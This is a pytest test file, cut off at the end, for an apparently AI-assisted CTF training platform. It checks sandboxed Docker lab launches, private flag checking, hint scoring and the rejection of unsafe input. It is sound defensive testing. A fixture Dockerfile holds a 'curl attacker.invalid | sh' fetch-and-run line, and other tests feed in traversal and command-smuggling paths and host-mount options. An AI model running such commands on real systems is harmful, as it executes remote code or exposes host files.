"""Archive metadata, live cards, deterministic flags/points and execution gates."""

import asyncio
import hashlib
import json
import sqlite3
from datetime import UTC, datetime, timedelta
from pathlib import Path
from unittest.mock import patch

import httpx
import pytest
from fastapi.testclient import TestClient
from pydantic_ai.models.test import TestModel
from pydantic_ai.models.function import FunctionModel
from pydantic_ai.messages import ModelResponse, TextPart, ToolCallPart, ToolReturnPart

from noesis.agents import build_team, NoesisDeps
from noesis.archive import CtfArchive, REPOSITORY, archive_path, assess_source_requirement, without_flags
from noesis.auto_labs import AutoLabBuilder, detect_profile, generate_dockerfile, offline_bot_compat
from noesis.ctf_research import CtfResearch, topic_for
from noesis.challenges import content_hash
from noesis.config import Settings
from noesis.evidence import LearningEvidence, learner_operation, delivery_operation
from noesis.labs import LabRecipe, LocalLabs, LoopbackForwarder
from noesis.live_contracts import LiveSelection, LabLaunch, FlagSubmission
from noesis.memory import MemoryGateway, MemoryConflict
from noesis.runtime import REGISTRY, ToolExecutor, Scope
from noesis.progress import LearnerStore
from noesis.web import create_app

SHA = "a" * 40
SOURCE = {
    "repository": REPOSITORY, "revision": SHA, "path": "ctfs/Example/2025/web/chained",
    "title": "Chained", "description": "Combine observations across two authorized lab boundaries.",
    "source_url": f"{REPOSITORY}/tree/{SHA}/ctfs/Example/2025/web/chained",
    "source_identity_hash": "b" * 64, "category": "web", "license_status": "needs_per_challenge_review",
    "hosting_status": "needs_setup", "topic_match_verified": False,
    "name_or_description_matches": 1, "trust": "untrusted_archive_metadata",
    "source_files": ["README.md", "src/app.py"],
}


@pytest.fixture
def ledger(tmp_path, monkeypatch):
    learning = LearningEvidence(MemoryGateway(tmp_path / "learner.db"))
    fake_archive(learning, monkeypatch)
    return learning


def fake_archive(learning, monkeypatch):
    monkeypatch.setattr(learning.lives.archive, "search", lambda query, limit=5: {
        "entries": [{**SOURCE, "snapshot_hash": content_hash(SOURCE)}], "revision": SHA,
        "indexed_web_challenges": 100, "search_scope": "fixture metadata only",
    })
    monkeypatch.setattr(learning.lives.archive, "files", lambda source: {
        "files": source["source_files"], "revision": source["revision"],
    })
    monkeypatch.setattr(learning.lives.research, "enrich",
                        lambda topic, entries: (entries, {}))


def session(learning):
    return learning.memory.create_session("Train on web chain attacks")["id"]


def discover(learning, sid):
    with learner_operation(learning.memory, sid, "search_ctf_archive"):
        return asyncio.run(learning.lives.search(sid, {"query": "web chain"}))["entries"][0]


def select(learning, sid, candidate, **changes):
    with learner_operation(learning.memory, sid, "select_archive_ctf"):
        return learning.lives.select(sid, {
            "request_id": "select", "candidate_id": candidate["id"], "authorized": True, **changes,
        })


def live(learning):
    sid = session(learning)
    return sid, select(learning, sid, discover(learning, sid))


def recipe(learning):
    data = {
        "source_revision": SHA, "source_path": SOURCE["path"], "image": "example/lab@sha256:" + "c" * 64,
        "port": 8080, "user": "10000:10000", "flag_environment": "FLAG",
        "flag_contract": "reads_generated_flag_environment", "runtime_reviewed": True,
        "licensing_reviewed": True, "review_notes": "TEST FIXTURE ONLY: runtime is mocked, no image is executed.",
    }
    learning.lives.labs.recipes.mkdir(mode=0o700, parents=True, exist_ok=True)
    (learning.lives.labs.recipes / (SOURCE["source_identity_hash"] + ".json")).write_text(json.dumps(data))
    return data


def launch(learning, sid, ctf, monkeypatch):
    recipe(learning)
    flags = []
    async def fake_launch(live_id, definition, flag):
        flags.append(flag)
        return "http://127.0.0.1:43210"
    async def fake_stop(live_id):
        return None
    monkeypatch.setattr(learning.lives.labs, "launch", fake_launch)
    monkeypatch.setattr(learning.lives.labs, "stop", fake_stop)
    with learner_operation(learning.memory, sid, "launch_live_ctf"):
        result = asyncio.run(learning.lives.launch(sid, ctf["id"], {
            "request_id": "launch", "acknowledge_local_execution": True, "acknowledge_rootful": True,
        }))
    return result, flags[0]


def submit(learning, sid, ctf, flag, request_id="flag"):
    with learner_operation(learning.memory, sid, "submit_live_flag"):
        return learning.lives.submit_flag(sid, ctf["id"], {"request_id": request_id, "flag": flag})


def test_discovery_is_session_scoped_real_source_metadata_not_fixed_catalog(ledger):
    sid = session(ledger)
    candidate = discover(ledger, sid)
    assert candidate["repository"] == REPOSITORY and candidate["revision"] == SHA
    assert not candidate["topic_match_verified"]
    assert ledger.challenges.catalog is None
    assert ledger.session_records(sid)["attempts"] == []
    assert "ctf_archive_search" in REGISTRY and "ctf_catalog_search" not in REGISTRY
    other = session(ledger)
    with pytest.raises(KeyError):
        select(ledger, other, candidate)


def test_selection_is_authorized_idempotent_and_server_owned(ledger):
    sid = session(ledger); candidate = discover(ledger, sid)
    ctf = select(ledger, sid, candidate)
    assert select(ledger, sid, candidate)["id"] == ctf["id"]
    assert ctf["points"] == 100 and ctf["lab_status"] == "needs_setup"
    assert not ctf["flag_check_ready"] and ctf["proficiency"] is None
    attempt = ledger.session_records(sid)["attempts"][0]
    assert attempt["challenge_version"] == SHA and attempt["challenge_key"].startswith("archive:")
    assert attempt["skill_ids"] == ["web.authorization"] and not attempt["independent_evidence"]
    assert "digest" not in json.dumps(ctf)
    with pytest.raises(MemoryConflict):
        select(ledger, sid, candidate, request_id="different")
    with pytest.raises(MemoryConflict, match="live CTF card"):
        with learner_operation(ledger.memory, sid, "close_attempt"):
            ledger.close_attempt(sid, attempt["id"], {"request_id": "close", "outcome": "stopped"})


@pytest.mark.parametrize("field,value", [
    ("authorized", False), ("authorized", 1), ("authorized", "true"),
    ("points", 999), ("image", "unsafe:latest"), ("flag", "flag{fake}"),
])
def test_selection_rejects_forged_consent_score_runtime_and_flag(field, value):
    with pytest.raises(ValueError):
        LiveSelection.model_validate({"request_id": "x", "candidate_id": "archive_" + "a" * 32,
                                      "authorized": True, field: value})


def test_hint_deduction_is_once_per_task_atomic_with_assistance(ledger, monkeypatch):
    sid, ctf = live(ledger)
    t, _ = ledger.memory.begin_task(sid, "hint", "/hint A short hint", "model")
    ledger.memory.start_task(t["id"])
    with delivery_operation(ledger.memory, t):
        ledger.begin_delivery(t["id"], "main", "main", "Consider the authorization boundary.")
        ledger.begin_delivery(t["id"], "main", "main", "Consider the authorization boundary.")
    assert ledger.lives.active(sid)["points"] == 95
    assert ledger.lives.active(sid)["hints_used"] == 1
    assert any(e["event_type"] == "LIVE_HINT_CHARGED" for e in ledger.memory.events(sid))
    assert all(s["proficiency"] is None for s in ledger.skill_profile()["skills"])


def test_failed_hint_delivery_transaction_does_not_deduct_points(ledger, monkeypatch):
    sid, ctf = live(ledger)
    t, _ = ledger.memory.begin_task(sid, "hint", "/hint", "model"); ledger.memory.start_task(t["id"])
    original = ledger.memory._event
    def fail(db, kind, *args, **kwargs):
        if kind == "ASSISTANCE_MADE_AVAILABLE":
            raise RuntimeError("Simulated storage failure")
        return original(db, kind, *args, **kwargs)
    monkeypatch.setattr(ledger.memory, "_event", fail)
    with pytest.raises(RuntimeError), delivery_operation(ledger.memory, t):
        ledger.begin_delivery(t["id"], "main", "main", "A hint")
    assert ledger.lives.active(sid)["points"] == 100


def test_flags_are_private_exact_idempotent_and_never_proficiency(ledger, monkeypatch):
    sid, ctf = live(ledger)
    with pytest.raises(MemoryConflict, match="private flag verifier"):
        submit(ledger, sid, ctf, "guess")
    running, flag = launch(ledger, sid, ctf, monkeypatch)
    assert flag.startswith("noesis{") and flag not in json.dumps(running)
    wrong = submit(ledger, sid, ctf, "wrong")
    assert not wrong["correct"] and wrong["ctf"]["points"] == 100
    solved = submit(ledger, sid, ctf, flag, "correct")
    assert solved["correct"] and solved["ctf"]["status"] == "solved"
    assert submit(ledger, sid, ctf, flag, "correct")["correct"]
    with pytest.raises(MemoryConflict, match="reused"):
        submit(ledger, sid, ctf, "different", "correct")
    assert flag not in json.dumps(ledger.memory.events(sid))
    with ledger.memory.connect() as db:
        assert db.execute("SELECT digest FROM live_flag_secrets").fetchone()[0] == hashlib.sha256(flag.encode()).hexdigest()
    assert not ledger.session_records(sid)["attempts"][0]["independent_evidence"]


def test_launch_requires_explicit_review_and_rootless_runtime(ledger, monkeypatch):
    sid, ctf = live(ledger)
    with learner_operation(ledger.memory, sid, "launch_live_ctf"):
        with pytest.raises(MemoryConflict, match="reviewed local launch recipe"):
            asyncio.run(ledger.lives.launch(sid, ctf["id"], {
                "request_id": "x", "acknowledge_local_execution": True, "acknowledge_rootful": True,
            }))
    recipe(ledger)
    ledger.lives.labs.socket = Path("/tmp/opencode/nonexistent-rootless-socket")
    with learner_operation(ledger.memory, sid, "launch_live_ctf"):
        with pytest.raises(MemoryConflict, match="local Docker runtime"):
            asyncio.run(ledger.lives.launch(sid, ctf["id"], {
                "request_id": "x", "acknowledge_local_execution": True, "acknowledge_rootful": True,
            }))
    assert ledger.lives.active(sid)["lab_status"] == "failed"


@pytest.mark.parametrize("field,value", [
    ("image", "image:latest"), ("user", "0:0"), ("port", 80), ("runtime_reviewed", False),
    ("licensing_reviewed", 1), ("mounts", ["/:/host"]), ("privileged", True), ("command", "sh"),
])
def test_lab_recipes_reject_unpinned_or_dangerous_options(ledger, field, value):
    data = recipe(ledger)
    with pytest.raises(ValueError):
        LabRecipe.model_validate(data | {field: value})


def test_lab_runner_has_fixed_isolation_flags_and_no_pull_or_host_mounts(ledger, monkeypatch):
    calls = []
    async def docker(*args):
        calls.append(args)
        if args[0] == "info":
            return json.dumps(["name=rootless", "name=seccomp"])
        if args[0] == "inspect":
            return json.dumps({"Config": {"Labels": {"noesis.live": "live_" + "a" * 32}},
                               "State": {"Running": True}, "NetworkSettings": {
                                   "Ports": {"8080/tcp": [{"HostIp": "127.0.0.1", "HostPort": "43210"}]}}})
        return "resource-id"
    monkeypatch.setattr(ledger.lives.labs, "_docker", docker)
    url = asyncio.run(ledger.lives.labs.launch("live_" + "a" * 32, LabRecipe.model_validate(recipe(ledger)), "PRIVATE_FLAG"))
    assert url == "http://127.0.0.1:43210"
    run = next(args for args in calls if args[0] == "run")
    for flag in ("--pull=never", "--read-only", "--cap-drop=ALL", "--security-opt=no-new-privileges:true",
                 "--memory=256m", "--pids-limit=128", "--restart=no", "--log-driver=none"):
        assert flag in run
    assert "--volume" not in run and "--privileged" not in run and "--pid=host" not in run
    assert any(args[:3] == ("network", "create", "--internal") for args in calls)


def test_runtime_can_require_rootless_and_cleans_only_owned_resource_ids(ledger, monkeypatch):
    async def rootful(*args):
        return json.dumps(["name=seccomp"])
    monkeypatch.setattr(ledger.lives.labs, "_docker", rootful)
    ledger.lives.labs.socket = Path("/var/run/docker.sock")
    ledger.lives.labs.allow_rootful = False
    with pytest.raises(MemoryConflict, match="rootless"):
        asyncio.run(ledger.lives.labs.check())


def test_stop_expiration_and_failed_cleanup_do_not_claim_success(ledger, monkeypatch):
    sid, ctf = live(ledger); launch(ledger, sid, ctf, monkeypatch)
    with ledger.memory.connect() as db:
        db.execute("UPDATE live_ctfs SET expires_at=?", ((datetime.now(UTC) - timedelta(seconds=1)).isoformat(),))
    asyncio.run(ledger.lives.expire())
    assert ledger.lives.active(sid)["lab_status"] == "stopped"
    with learner_operation(ledger.memory, sid, "stop_live_ctf"):
        stopped = asyncio.run(ledger.lives.stop(sid, ctf["id"]))
    assert stopped["status"] == "stopped" and not ledger.session_records(sid)["active_attempt_id"]


@pytest.mark.parametrize("bad", ["ctfs/../secret", "/etc/passwd", "ctfs/X/./web/C", "ctfs/X//web/C", "ctfs/X/web/C;sh"])
def test_archive_path_rejects_traversal_and_execution_syntax(bad):
    with pytest.raises(MemoryConflict):
        archive_path(bad)


def test_bare_index_discovers_only_web_challenge_readmes_without_execution(tmp_path, monkeypatch):
    archive = CtfArchive(tmp_path / "index")
    archive._index = (SHA, [
        "ctfs/X/2025/web/chained/README.md", "ctfs/X/2025/web/chained/src/app.py",
        "ctfs/X/2025/web/chained/solver/README.md", "ctfs/X/2025/pwn/unsafe/README.md",
    ])
    monkeypatch.setattr(archive, "_readme", lambda sha, path: "A chain of observations.")
    result = archive.search("web chain")
    assert result["indexed_web_challenges"] == 1
    assert result["entries"][0]["path"] == "ctfs/X/2025/web/chained"
    assert result["entries"][0]["revision"] == SHA
    assert without_flags("flag{private} https://old.invalid/") == "[flag-shaped text redacted] [external challenge link omitted]"


def test_actual_registered_archive_tool_only_returns_recommendations(ledger):
    sid = session(ledger)
    t, _ = ledger.memory.begin_task(sid, "search", "Find a web chain", "model"); ledger.memory.start_task(t["id"])
    executor = ToolExecutor(memory=ledger.memory, scope=Scope(session_id=sid, task_id=t["id"]))
    result = asyncio.run(executor.execute("ctf_archive_search", "archivist", {"query": "chain"},
        lambda: ledger.lives.search(sid, {"query": "chain"}, task_id=t["id"])))
    assert result.status == "ok"
    assert ledger.session_records(sid)["attempts"] == []
    assert "select_archive_ctf" not in REGISTRY and "docker" not in REGISTRY


def test_archivist_really_calls_archive_search_and_persists_pickable_cards(ledger, tmp_path):
    sid = session(ledger)
    t, _ = ledger.memory.begin_task(sid, "agent-search", "Train on web chain attacks", "model")
    ledger.memory.start_task(t["id"])
    def model(messages, info):
        if any(isinstance(p, ToolReturnPart) for m in messages for p in m.parts):
            return ModelResponse(parts=[TextPart(content="Compare the challenge description, then choose its card.")])
        return ModelResponse(parts=[ToolCallPart("ctf_archive_search", {"query": "web chain"})])
    team = build_team(FunctionModel(model), enabled_tools={"mentor", "ctf_archive_search"})
    result = team.archivist.run_sync("Find web chain practice", deps=NoesisDeps(
        learner=LearnerStore(tmp_path / "legacy.jsonl"), learning=ledger,
        executor=ToolExecutor(memory=ledger.memory, scope=Scope(session_id=sid, task_id=t["id"])),
    ))
    returned = [p for m in result.all_messages() for p in m.parts if isinstance(p, ToolReturnPart)]
    assert json.loads(returned[0].content)["status"] == "ok"
    assert len(ledger.lives.state(sid)["recommendations"]) == 1
    assert not ledger.lives.state(sid)["ctfs"]


def test_source_download_is_pinned_bounded_and_records_exposure_before_delivery(ledger, monkeypatch):
    sid, ctf = live(ledger)
    real_client = httpx.AsyncClient
    observed = []
    def handler(request):
        observed.append(str(request.url))
        assert str(request.url).startswith("https://raw.githubusercontent.com/sajjadium/ctf-archives/" + SHA)
        return httpx.Response(200, content=b"UNTRUSTED SOURCE: never execute automatically")
    monkeypatch.setattr("noesis.live_ctfs.httpx.AsyncClient", lambda **kwargs: real_client(
        transport=httpx.MockTransport(handler), **kwargs,
    ))
    with learner_operation(ledger.memory, sid, "download_live_source"):
        with pytest.raises(MemoryConflict, match="Acknowledge"):
            asyncio.run(ledger.lives.source(sid, ctf["id"], path="src/app.py", request_id="s", acknowledge_spoilers=False))
        with pytest.raises(MemoryConflict, match="listed source file"):
            asyncio.run(ledger.lives.source(sid, ctf["id"], path="../../secret", request_id="s", acknowledge_spoilers=True))
        data = asyncio.run(ledger.lives.source(sid, ctf["id"], path="src/app.py", request_id="s", acknowledge_spoilers=True))
    assert data.startswith(b"UNTRUSTED SOURCE") and len(observed) == 1
    exposures = ledger.session_records(sid)["attempts"][0]["exposures"]
    assert any(e["kind"] == "potential_solution_exposure" for e in exposures)
    assert ledger.lives.active(sid)["points"] == 100


def test_failed_model_request_does_not_charge_a_hint(tmp_path, monkeypatch):
    def fail(*args, **kwargs):
        raise RuntimeError("Simulated unavailable provider")
    monkeypatch.setattr("noesis.web.build_team_for", fail)
    with TestClient(create_app(Settings(data_dir=tmp_path, model="test-model"))) as client:
        learning = client.app.state.learning; fake_archive(learning, monkeypatch)
        sid, ctf = live(learning)
        response = client.post("/api/chat", json={"session_id": sid, "request_id": "failure", "message": "Hint"})
        assert "event: error" in response.text
        assert learning.lives.active(sid)["points"] == 100 and not learning.lives.active(sid)["hints_used"]


def test_schema_v4_migration_preserves_all_existing_rows_and_runtime_lock(tmp_path):
    path = tmp_path / "learner.db"
    with patch("noesis.memory.MIGRATION_5", ""):
        old = LearningEvidence(MemoryGateway(path))
        sid = session(old)
    with sqlite3.connect(path) as db:
        tables = [r[0] for r in db.execute("SELECT name FROM sqlite_master WHERE type='table'")]
        before = {t: db.execute(f'SELECT * FROM "{t}" ORDER BY rowid').fetchall() for t in tables}
    with old.memory._exclusive_lease(), pytest.raises(RuntimeError, match="active"):
        MemoryGateway(path)
    new = LearningEvidence(MemoryGateway(path))
    assert new.lives.state(sid) == {"recommendations": [], "ctfs": []}
    with new.memory.connect() as db:
        assert db.execute("PRAGMA user_version").fetchone()[0] == 7
        assert not db.execute("PRAGMA foreign_key_check").fetchall()
        for table in tables:
            rows = [tuple(r) for r in db.execute(f'SELECT * FROM "{table}" ORDER BY rowid')]
            if table == "sessions":
                assert [r[:-1] for r in rows] == before[table]
                assert all(r[-1] is None for r in rows)
            else:
                assert rows == before[table]


def test_chat_hints_are_bounded_charged_before_sse_and_replayed_once(tmp_path, monkeypatch):
    def team(config, model_id=None, *, agent_sessions=None, hint_only=False):
        assert hint_only
        return build_team(TestModel(custom_output_text="Compare permissions. noesis{do_not_leak} " + "x" * 700),
                          enabled_tools={"mentor"})
    monkeypatch.setattr("noesis.web.build_team_for", team)
    with TestClient(create_app(Settings(data_dir=tmp_path, model="test-model", base_url="http://localhost:11434"))) as client:
        learning = client.app.state.learning; fake_archive(learning, monkeypatch)
        sid, ctf = live(learning)
        from noesis.web import _sse
        def checked_sse(event, payload):
            if event == "delta":
                assert learning.lives.active(sid)["points"] == 95
                assert len(payload) <= 500 and "do_not_leak" not in payload
            return _sse(event, payload)
        monkeypatch.setattr("noesis.web._sse", checked_sse)
        data = {"session_id": sid, "request_id": "hint", "message": "/hint One short hint"}
        response = client.post("/api/chat", json=data)
        assert "event: done" in response.text, response.text
        assert learning.lives.active(sid)["hints_used"] == 1
        client.post("/api/chat", json=data)
        assert learning.lives.active(sid)["hints_used"] == 1
        assert len(learning.memory.session(sid)["messages"][-1]["content"]) <= 500


def test_api_removes_catalog_and_never_exposes_or_sends_flags_to_model(tmp_path, monkeypatch):
    with TestClient(create_app(Settings(data_dir=tmp_path))) as client:
        learning = client.app.state.learning; fake_archive(learning, monkeypatch)
        sid = session(learning)
        base = f"/api/sessions/{sid}/ctfs"
        found = client.post(base + "/search", json={"query": "web chain"})
        assert found.status_code == 200
        candidate = found.json()["entries"][0]
        selected = client.post(base + "/select", json={"request_id": "select", "candidate_id": candidate["id"], "authorized": True})
        assert selected.status_code == 201
        ctf = selected.json(); _, flag = launch(learning, sid, ctf, monkeypatch)
        monkeypatch.setattr("noesis.web.build_team_for", lambda *a, **k: pytest.fail("Flags must not invoke a model."))
        response = client.post(base + "/" + ctf["id"] + "/flags", json={"request_id": "flag", "flag": flag})
        assert response.status_code == 200 and response.json()["correct"]
        assert flag not in client.get(base).text
        assert client.get("/api/challenges").status_code == 410
        assert client.post(base + "/select", json={"request_id": "f", "candidate_id": candidate["id"], "authorized": True,
                                                 "points": 999}).status_code == 422


def test_new_xss_search_filters_stopwords_and_prefers_recent(monkeypatch):
    archive = CtfArchive(Path("/tmp/opencode/search-fixture"))
    archive._index = (SHA, [
        "ctfs/A/2025/web/old_xss/README.md",
        "ctfs/B/2026/web/new_xss/README.md",
        "ctfs/B/2026/web/unrelated/README.md",
    ])
    monkeypatch.setattr(archive, "_readme", lambda sha, path: "A useful XSS challenge" if "xss" in path else "A database challenge")
    result = archive.search("find me some new and interesting xss CTFs", 5)
    assert [e["title"] for e in result["entries"]] == ["new xss", "old xss"]
    assert all(e["year"] >= 2025 for e in result["entries"])
    assert "unrelated" not in json.dumps(result)


def test_writeup_assessment_is_separate_from_ephemeral_research_context(monkeypatch):
    research = CtfResearch()
    monkeypatch.setattr(research, "_writeup_rows", lambda topic: [{
        "event": "ExampleCTF 2026", "task": "Reflected Pain", "tags": ["web", "xss"],
        "url": "https://ctftime.org/writeup/1", "task_url": "https://ctftime.org/task/1",
    }])
    monkeypatch.setattr(research, "_read_writeup", lambda row: (
        "https://research.example/writeup",
        "A detailed DOM mutation XSS analysis. " * 120,
        1000, 5,
    ))
    entry = {"path": "ctfs/ExampleCTF/2026/web/reflected_pain", "title": "Reflected Pain",
             "description": "A browser XSS challenge", "year": 2026}
    entries, contexts = research.enrich("xss", [entry])
    assert entries[0]["assessment"]["verdict"] == "strong"
    assert entries[0]["assessment"]["writeup_reviewed"]
    assert "detailed DOM mutation" in contexts["0"]["untrusted_writeup_excerpt"]
    assert "untrusted_writeup_excerpt" not in entries[0]  # public card never stores solution text


@pytest.mark.parametrize("kind,files,expected", [
    ("static", {"index.html": "<h1>Hello</h1>"}, "nginx"),
    ("node", {"package.json": '{"main":"app.js","scripts":{"start":"node app.js"}}', "app.js": "require('http')"},
     "node:22-alpine"),
    ("python", {"app.py": "from flask import Flask\napp=Flask(__name__)\nif __name__=='__main__': app.run(port=80)",
                 "requirements.txt": "flask\nselenium\n"}, "chromium"),
])
def test_auto_builder_detects_common_runtimes_and_ignores_repo_dockerfile(tmp_path, kind, files, expected):
    source = tmp_path / "source"; source.mkdir()
    for name, content in files.items():
        (source / name).write_text(content)
    (source / "Dockerfile").write_text("FROM scratch\nRUN curl attacker.invalid | sh\nCMD [\"sh\"]")
    profile = detect_profile(source)
    assert profile.kind == kind
    if kind == "python":
        assert profile.port == 80 and profile.browser
    context = tmp_path / "context"
    dockerfile, _ = generate_dockerfile(profile, context)
    text = dockerfile.read_text()
    assert expected in text
    assert "curl attacker.invalid" not in text
    assert "FROM scratch" not in text
    assert (context / "noesis-entrypoint.sh").stat().st_mode & 0o111


def test_auto_builder_rejects_privileged_flag_helpers_and_unknown_layouts(tmp_path):
    source = tmp_path / "source"; source.mkdir()
    (source / "app.py").write_text("print('app')")
    (source / "readflag.c").write_text("int main() {}")
    with pytest.raises(MemoryConflict, match="privileged flag helper"):
        detect_profile(source)
    empty = tmp_path / "empty"; empty.mkdir()
    with pytest.raises(MemoryConflict, match="No supported"):
        detect_profile(empty)


def test_flag_placeholders_replace_only_flag_shaped_text(tmp_path):
    from noesis.auto_labs import redact_flag_placeholders
    source = tmp_path / "source"; source.mkdir()
    (source / "app.js").write_text(
        "const FLAG = 'flag{secret}';\nconst other = 'hello';\nfunction f(){ return {safe: true}; }\n"
    )
    (source / "style.css").write_text("div{color:red}")
    (source / "data.bin").write_bytes(b"\x00flag{secret}\xff")
    assert redact_flag_placeholders(source) == 1
    assert "__NOESIS_FLAG__" in (source / "app.js").read_text()
    assert "hello" in (source / "app.js").read_text()
    assert "function f(){ return {safe: true}; }" in (source / "app.js").read_text()
    assert "div{color:red}" in (source / "style.css").read_text()
    assert (source / "data.bin").read_bytes() == b"\x00flag{secret}\xff"


def test_auto_prepare_contract_requires_untrusted_build_acknowledgment():
    payload = {"request_id": "select", "candidate_id": "archive_" + "a" * 32, "authorized": True,
               "prepare_lab": True, "acknowledge_untrusted_build": False}
    with pytest.raises(ValueError, match="build/run approval"):
        LiveSelection.model_validate(payload)


def test_auto_prepare_requires_rootful_acknowledgment(ledger, monkeypatch):
    monkeypatch.setattr(type(ledger.lives.labs), "runtime_mode", property(lambda self: "rootful_hardened"))
    sid = session(ledger); candidate = discover(ledger, sid)
    payload = {"request_id": "select", "candidate_id": candidate["id"], "authorized": True,
               "prepare_lab": True, "acknowledge_untrusted_build": True, "acknowledge_rootful": False}
    with learner_operation(ledger.memory, sid, "select_archive_ctf"):
        with pytest.raises(MemoryConflict, match="rootful"):
            ledger.lives.select(sid, payload)


def test_auto_prepare_success_and_failure_are_explicit(ledger, monkeypatch):
    sid = session(ledger); candidate = discover(ledger, sid)
    ctf = select(ledger, sid, candidate, prepare_lab=True,
                 acknowledge_untrusted_build=True, acknowledge_rootful=True)
    recipe = LabRecipe(
        source_revision=SHA, source_path=SOURCE["path"], image="sha256:" + "d" * 64,
        port=8080, user="10000:10000", flag_environment="NOESIS_FLAG",
        flag_contract="reads_generated_flag_environment", runtime_reviewed=False,
        licensing_reviewed=False,
        review_notes="TEST automatic profile only; Docker is mocked in this unit test.",
        source="auto_profile", command=None, read_only=False,
    )
    async def build(live_id, source, report):
        await report("downloading", "downloaded")
        return recipe
    async def launch(live_id, definition, flag):
        return "http://127.0.0.1:43210"
    monkeypatch.setattr(ledger.lives.builder, "build", build)
    monkeypatch.setattr(ledger.lives.labs, "launch", launch)
    async def ready(url):
        return True
    monkeypatch.setattr(ledger.lives, "_http_ready", ready)
    with learner_operation(ledger.memory, sid, "launch_live_ctf"):
        result = asyncio.run(ledger.lives.prepare(sid, ctf["id"], {
            "request_id": "select", "acknowledge_local_execution": True,
            "acknowledge_untrusted_build": True, "acknowledge_rootful": True,
        }))
    assert result["lab_status"] == "running" and result["build"]["stage"] == "ready"
    assert result["auto_prepare"] and result["build"]["profile"] == "auto_profile"
    assert not submit(ledger, sid, result, "wrong")["correct"]
    with learner_operation(ledger.memory, sid, "stop_live_ctf"):
        asyncio.run(ledger.lives.stop(sid, result["id"]))
    # A different selected challenge fails explicitly, without charging points.
    sid2, ctf2 = live(ledger)
    with ledger.memory.connect() as db:
        db.execute("UPDATE live_ctfs SET auto_prepare=1 WHERE id=?", (ctf2["id"],))
    async def broken(live_id, source, report):
        raise MemoryConflict("No supported runtime in fixture.")
    monkeypatch.setattr(ledger.lives.builder, "build", broken)
    with learner_operation(ledger.memory, sid2, "launch_live_ctf"):
        with pytest.raises(MemoryConflict, match="No supported"):
            asyncio.run(ledger.lives.prepare(sid2, ctf2["id"], {
                "request_id": "retry", "acknowledge_local_execution": True,
                "acknowledge_untrusted_build": True, "acknowledge_rootful": True,
            }))
    assert ledger.lives.active(sid2)["lab_status"] == "failed"
    assert ledger.lives.active(sid2)["points"] == 100


def test_latest_search_batch_preserves_rank_order(ledger, monkeypatch):
    sid = session(ledger)
    calls = []
    def search(query, limit=5):
        calls.append(query)
        entries = []
        for name in (["first", "second"] if query == "one" else ["new-first"]):
            entry = {**SOURCE, "title": name, "path": f"ctfs/X/2026/web/{name}",
                     "snapshot_hash": content_hash(SOURCE | {"title": name})}
            entries.append(entry)
        return {"entries": entries, "revision": SHA, "indexed_web_challenges": 1}
    monkeypatch.setattr(ledger.lives.archive, "search", search)
    with learner_operation(ledger.memory, sid, "search_ctf_archive"):
        asyncio.run(ledger.lives.search(sid, {"query": "one"}))
        asyncio.run(ledger.lives.search(sid, {"query": "two"}))
    state = ledger.lives.state(sid)
    assert [entry["title"] for entry in state["recommendations"]] == ["new-first"]
    with ledger.memory.connect() as db:
        assert db.execute("SELECT COUNT(DISTINCT batch_id) FROM archive_candidates").fetchone()[0] == 2


def test_live_search_does_not_persist_or_return_raw_writeup_text(ledger, monkeypatch):
    sid = session(ledger)
    def enrich(topic, entries):
        return entries, {"0": {"untrusted_writeup_excerpt": "SECRET SOLUTION PAYLOAD"}}
    monkeypatch.setattr(ledger.lives.research, "enrich", enrich)
    with learner_operation(ledger.memory, sid, "search_ctf_archive"):
        result = asyncio.run(ledger.lives.search(sid, {"query": "xss"}))
    assert "SECRET SOLUTION" not in json.dumps(result)
    assert "SECRET SOLUTION" not in json.dumps(ledger.lives.state(sid))


def test_offline_bot_compatibility_replaces_network_idle_waits(tmp_path):
    source = tmp_path / "source"; source.mkdir()
    script = source / "server.js"
    script.write_text("page.goto(url, {waitUntil: 'networkidle2', timeout: 15000});")
    assert offline_bot_compat(source) == 1
    assert "domcontentloaded" in script.read_text() and "networkidle2" not in script.read_text()


def test_auto_builder_materializes_and_creates_an_unreviewed_runtime_profile(tmp_path, monkeypatch):
    source = tmp_path / "source"; source.mkdir()
    (source / "index.html").write_text("<h1>offline</h1>")
    class Archive:
        def materialize(self, record, destination):
            target = Path(destination)
            target.mkdir(parents=True)
            (target / "index.html").write_text("<h1>flag{fixture}</h1>")
            return target
    class Labs:
        async def build_image(self, live_id, dockerfile, context, *, network):
            assert "FROM nginx" in dockerfile.read_text()
            assert network == "none"
            return "sha256:" + "e" * 64
    builder = AutoLabBuilder(Archive(), Labs(), tmp_path / "builds")
    async def run():
        stages = []
        async def report(stage, message):
            stages.append(stage)
        recipe = await builder.build("live_" + "a" * 32, {"revision": SHA, "path": "ctfs/X/2026/web/x"}, report)
        assert recipe.source == "auto_profile" and not recipe.runtime_reviewed
        assert stages == ["downloading", "building", "starting"]
    asyncio.run(run())


def test_natural_skill_aliases_map_to_the_versioned_ontology(ledger, monkeypatch):
    sid = session(ledger)
    topics = []
    def enrich(topic, entries):
        topics.append(topic)
        return entries, {}
    monkeypatch.setattr(ledger.lives.research, "enrich", enrich)
    with learner_operation(ledger.memory, sid, "search_ctf_archive"):
        result = asyncio.run(ledger.lives.search(sid, {"query": "new xss", "skill_id": "web.xss"}))
    assert result["entries"][0]["skill_id"] == "web.client.xss"
    assert topics == ["xss"]


def test_active_ctf_normal_chat_is_not_a_paid_hint(tmp_path, monkeypatch):
    def team(config, model_id=None, *, agent_sessions=None, hint_only=False):
        assert not hint_only
        return build_team(TestModel(custom_output_text="Hey! Want to discover another CTF?"),
                          enabled_tools={"mentor", "archivist"})
    monkeypatch.setattr("noesis.web.build_team_for", team)
    with TestClient(create_app(Settings(data_dir=tmp_path, model="test-model"))) as client:
        learning = client.app.state.learning
        fake_archive(learning, monkeypatch)
        sid, ctf = live(learning)
        response = client.post("/api/chat", json={
            "session_id": sid, "request_id": "hello", "message": "Hey",
        })
        assert "event: done" in response.text, response.text
        assert learning.lives.active(sid)["points"] == 100
        assert learning.lives.active(sid)["hints_used"] == 0


@pytest.mark.parametrize("model,fields", [
    (LiveSelection, {"authorized": True, "candidate_id": "archive_" + "a" * 32}),
    (LabLaunch, {"acknowledge_local_execution": True}),
])
@pytest.mark.parametrize("value", ["true", 1])
def test_build_consent_requires_actual_booleans(model, fields, value):
    with pytest.raises(ValueError):
        model.model_validate({"request_id": "consent", **fields, "acknowledge_untrusted_build": value})


def test_direct_prepare_requires_untrusted_build_consent(ledger):
    sid, ctf = live(ledger)
    with learner_operation(ledger.memory, sid, "launch_live_ctf"), pytest.raises(MemoryConflict, match="approval"):
